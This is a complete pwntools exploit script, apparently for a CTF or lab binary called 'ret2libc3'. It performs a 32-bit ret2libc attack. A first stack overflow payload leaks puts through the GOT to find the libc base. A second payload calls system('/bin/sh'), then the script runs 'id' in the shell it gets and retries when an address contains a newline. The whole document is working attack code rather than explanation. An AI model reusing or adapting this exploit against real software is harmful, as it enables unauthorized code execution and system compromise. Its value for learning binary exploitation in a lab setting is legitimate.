from pwn import *
context.update(arch="i386", os="linux", log_level="info")
BIN = "../bin/ret2libc3"
LIBC = "/lib32/libc.so.6"
OFFSET = 0x4c
PUTS_PLT = 0x08049050
PUTS_GOT = 0x0804c008
MAIN = 0x080491b2
libc = ELF(LIBC, checksec=False)
def attempt(i):
    p = process(BIN)
    p.recvuntil(b"name:")
    payload1 = flat(b"A" * OFFSET, PUTS_PLT, MAIN, PUTS_GOT)
    p.sendline(payload1)
    p.recvuntil(b"bye.\n")
    leak = p.recvn(4)
    puts_addr = u32(leak)
    base = puts_addr - libc.symbols["puts"]
    system = base + libc.symbols["system"]
    binsh = base + next(libc.search(b"/bin/sh"))
    if b"\n" in p32(system) or b"\n" in p32(binsh):
        log.warning("地址中含 0x0a，gets 会截断，重试")
        p.close()
        return None
    p.recvuntil(b"name:")
    payload2 = flat(b"A" * OFFSET, system, 0xdeadbeef, binsh)
    p.sendline(payload2)
    p.recvuntil(b"bye.")
    p.sendline(b"id; echo PWNED_RET2LIBC3; exit")
    return p.recvall(timeout=3)
def main():
    for i in range(10):
        out = attempt(i)
        if out and b"PWNED_RET2LIBC3" in out:
            print(out.decode("latin-1"))
            return
if __name__ == "__main__":
    main()
